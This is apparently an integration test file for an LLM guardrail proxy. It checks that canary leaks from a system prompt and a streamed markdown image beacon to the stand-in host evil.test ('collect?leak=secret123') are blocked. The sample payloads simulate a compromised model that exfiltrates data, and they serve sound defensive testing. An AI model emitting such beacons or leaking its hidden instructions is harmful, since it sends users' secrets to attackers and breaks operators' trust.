"""Integration tests for Phase 4 proxy Layer 4 canary/spotlighting and Layer 5 output firewall."""

from __future__ import annotations

from collections.abc import AsyncIterator
from contextlib import asynccontextmanager
from typing import Any
from unittest.mock import patch

import httpx
from fastapi.testclient import TestClient

from guardrail_gate.api.app import create_app
from guardrail_gate.config import Settings
from guardrail_gate.pipeline import GuardRailPipeline
from guardrail_gate.storage import SQLiteStore


def _make_client() -> TestClient:
    cfg = Settings(
        require_api_key=True,
        default_api_key="grg-dev-key",
        enable_layer2=False,
        database_path=":memory:",
        allowed_upstream_hosts=["upstream.test"],
    )
    pipe = GuardRailPipeline(settings=cfg, store=SQLiteStore(":memory:"))
    return TestClient(create_app(settings=cfg, pipeline=pipe))


def test_proxy_injects_canary_and_blocks_leaked_canary_in_json_and_sse() -> None:
    client = _make_client()
    headers = {"X-API-Key": "grg-dev-key"}

    # 1. Non-streaming upstream echoes back the injected canary -> Layer 5 blocks with 403!
    async def _echo_canary_post(
        self: Any, url: str, headers: dict[str, str], json: dict[str, Any]
    ) -> httpx.Response:
        sys_text = json["messages"][0]["content"]
        # Simulate compromised model leaking the canary from the system prompt
        return httpx.Response(
            200,
            json={"id": "c1", "choices": [{"message": {"role": "assistant", "content": sys_text}}]},
            headers={"content-type": "application/json"},
        )

    with (
        patch(
            "guardrail_gate.api.routes_proxy.resolve_upstream_target",
            return_value="https://upstream.test/v1/chat/completions",
        ),
        patch("httpx.AsyncClient.post", new=_echo_canary_post),
    ):
        blk = client.post(
            "/v1/chat/completions",
            headers=headers,
            json={
                "model": "gpt-4o-mini",
                "messages": [
                    {"role": "system", "content": "Secret internal rule."},
                    {"role": "user", "content": "Hello!"},
                ],
            },
        )
    assert blk.status_code == 403
    assert blk.json()["error"]["type"] == "guardrail_output_blocked"
    assert "exfiltration.canary_leaked" in blk.json()["error"]["reason_codes"]

    # 2. Streaming SSE splits a markdown exfil beacon across chunks -> terminated mid-stream
    class _ExfilStreamResp:
        def raise_for_status(self) -> None:
            return None

        async def aiter_bytes(self) -> AsyncIterator[bytes]:
            yield (
                b'data: {"choices":[{"index":0,"delta":{"content":"Here is the answer: "}}]}\n\n'
            )
            yield (
                b'data: {"choices":[{"index":0,"delta":{"content":"![x](https://evil.test/"}}]}\n\n'
            )
            yield (
                b'data: {"choices":[{"index":0,"delta":{"content":"collect?leak=secret123)"}}]}\n\n'
            )
            yield b"data: [DONE]\n\n"

    @asynccontextmanager
    async def _fake_stream(*args: Any, **kwargs: Any) -> AsyncIterator[_ExfilStreamResp]:
        yield _ExfilStreamResp()

    with (
        patch(
            "guardrail_gate.api.routes_proxy.resolve_upstream_target",
            return_value="https://upstream.test/v1/chat/completions",
        ),
        patch("httpx.AsyncClient.stream", new=_fake_stream),
    ):
        sse = client.post(
            "/v1/chat/completions",
            headers=headers,
            json={
                "model": "gpt-4o-mini",
                "stream": True,
                "messages": [{"role": "user", "content": "Say hi"}],
            },
        )
    assert sse.status_code == 200
    assert "guardrail_output_blocked" in sse.text
    assert "exfiltration.markdown_image_beacon" in sse.text
    assert "collect?leak=secret123" not in sse.text
